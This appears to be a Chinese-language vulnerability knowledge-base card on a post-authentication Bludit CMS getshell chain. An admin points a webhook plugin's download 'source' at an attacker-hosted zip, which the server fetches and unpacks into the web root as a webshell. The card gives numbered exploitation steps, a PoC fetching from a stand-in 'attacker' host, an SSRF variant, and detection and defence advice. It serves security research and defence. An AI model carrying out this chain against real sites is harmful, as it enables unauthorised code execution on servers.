---
id: web-php-bludit-plugin-webhook-downloadfiles-unzip-webshell
title: Bludit CMS 后台插件 webhook 触发 downloadfiles/TCP::download：远程下载压缩包解压到 remote-content 目录写 webshell
type: scenario
domain: web
path: web/php/rce
technique: bludit-plugin-webhook-downloadfiles-unzip-webshell
tags:
- php
- bludit
- cms
- webshell
- arbitrary-file-write
- plugin
- webhook
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V886
  verified_at: '2026-11-17T03:27:56+08:00'
  notes: '已对照原文文字核对：edit-category/general 写 JSON 点因首行拼接 defined(''BLUDIT'') or die 且无文件包含而未打通（skipped 合理）；插件机制（后台安装/activate、site.php 遍历已激活插件调用 beforeall）、downloadfiles→TCP::download(source,destination) 下载后解压到目标文件所在 remote-content 目录、try webhook 写配置并访问路由触发 beforeall、最终 getshell，均与正文描述一致，卡中 PoC（后台改 source→try webhook→访问路由→解压 webshell）结构与原文一致。限制：本篇 0 张本地图，content.md 28 处 j1ang.oss-cn-hangzhou.aliyuncs.com 外链图与 img_remote 10 个文件均为 380 字节 AccessDenied XML（bucket referer 防盗链），全部不可读——具体插件名、source 字段名、webshell 最终路径与 getshell 截图无法从图片确认，卡片保持泛化并 confidence: medium 是合理的；外链图不可读限制已如实记录。PoC 未本机复跑。原文未写受影响版本区间，未设置 affected_versions。dedup：与 CmsEasy/极致CMS 的『后台下载+解压写马』为同模式不同产品/触发链（related，非同链），dedup_review 成立。无 sources/source_url。'
url: /docs/web/php/rce/web-php-bludit-plugin-webhook-downloadfiles-unzip-webshell/
draft: false
kb_aliases:
- Bludit 后台 RCE
- Bludit 插件 getshell
- Bludit webhook 利用
- downloadfiles TCP::download
- remote-content 解压写马
---

## 一句话结论

Bludit CMS 的后台插件机制存在一条后台 getshell 链：某些插件带有 webhook 配置与 `downloadfiles` 功能，其内部经 `TCP::download` 把配置中 `source` 指定的 URL 下载成文件并自动解压到 `remote-content` 目录；拿到后台后把 source 改为攻击者服务器上含 PHP 木马的压缩包，保存并触发 try webhook，再访问 webhook 路由触发插件 `beforeall`，即可远程下载解压把 webshell 写进 Web 目录。

## 原理

- Bludit 不使用数据库，数据以 JSON 文件保存。通用文件写入函数会在写出的文件首行拼接 `defined('BLUDIT') or die(...)`，而 `BLUDIT` 常量只在入口文件定义，站内也没有可利用的文件包含——因此直接经 JSON 数据写点注入 PHP 代码走不通。
- 转向插件机制：后台可以从本地 `bl-plugins` 目录安装/激活插件；渲染入口会遍历所有插件实例，并在请求处理早期对**已激活**插件调用其 `beforeall` 方法。
- 存在带 webhook 功能的第三方插件：它把 webhook 配置写入插件配置文件，后台的「try webhook」动作会产生对应路由；访问该路由即触发插件 `beforeall`。
- 该插件的下载逻辑 `downloadfiles` → `TCP::download(source, destination)` 会从可控 `source` URL 拉取内容写入目标文件，随后把压缩包解压到目标文件所在目录（如 `remote-content`）。`source` 来自插件配置且可由后台修改，于是形成「任意 URL 下载 + 自动解压」原语。
- 组合后：后台改 source → 触发 webhook 路由 → 服务器主动下载攻击者的 zip 并解压 → zip 内的 PHP 文件落到 Web 可访问目录 → getshell。本质是后台功能滥用导致任意文件写，而非 PHP 层面的代码漏洞。

## 触发条件

- 已获得 Bludit 后台管理员权限（弱口令、凭据泄露等）。
- 目标安装并激活了带 webhook/downloadfiles 功能的插件（插件本身提供 source URL 配置）。
- Bludit 服务器可出站访问攻击者托管的 URL。
- 解压目标目录位于 Web 根下且可写（如插件的 remote-content），解压出的 PHP 可被访问执行。

## 利用步骤

1. 登录 Bludit 后台，安装并激活带 webhook 功能的插件。
2. 在插件配置中把 `source` 改为攻击者服务器上的恶意压缩包 URL（zip 内含 `shell.php` 等 webshell）。
3. 保存配置后点击 try webhook，把 webhook 写入插件配置并得到其路由。
4. 访问该 webhook 路由，触发插件 `beforeall` → `downloadfiles` → `TCP::download` 下载压缩包并解压到 remote-content 目录。
5. 访问解压出的 PHP 文件路径，连接 webshell 获取命令执行。

## PoC

```text
# 1) 攻击者服务器准备压缩包（含 shell.php），可被目标出站访问
http://attacker/shell.zip  ->  shell.php

# 2) Bludit 后台 -> 插件配置：source 改为上述 URL，保存
# 3) 点击 try webhook，访问生成的 webhook 路由触发 beforeall
# 4) 服务器下载 shell.zip 并解压到 remote-content 目录
# 5) 访问解压后的 webshell
http://target/bl-plugins/<plugin>/remote-content/shell.php
```

具体插件名与配置字段名以目标安装的插件为准；利用点为「后台可控 source + TCP::download + 自动解压」。

## 变体与关联

- [[web-php-hadsky-filesmanager-arbitrary-file-write-getshell]]：后台文件管理器直接写文件的同类后台 getshell 模式。
- [[web-php-taocms-file-manager-arbitrary-read-write-delete]]：后台文件管理功能滥用，可作为对比。
- [[web-php-dedecms-cve-2022-30508-upload-delete-path-traversal]]：CMS 后台上传/删除类功能导致文件写删的同类面。
- 变体：任何「后台可配置远程 URL + 服务端下载 + 解压」的插件/功能都可套用；也可把 source 指向内网地址做 SSRF 或指向攻击者压缩包做写马。
- 边界：插件未安装/未激活、服务器不出网、remote-content 不可写或 PHP 被禁时失效；后台弱口令是前提。

## 检测与防御

- 检测：Bludit 服务器向不可信外部地址发起 HTTP 下载；插件目录/remote-content 下新增 PHP 文件；插件配置中 source 被改为外部 URL；后台出现 try webhook 与异常插件激活记录。
- 防御：后台强制强口令并限制访问来源；只从可信来源安装插件并做代码审计；禁用插件中的远程下载与自动解压功能，或在解压前校验压缩包内容与目标路径；Web 目录禁止写入可执行脚本（文件完整性监控）。
- 加固：Web 进程最小权限；监控 webhook 路由的异常访问与出站连接。
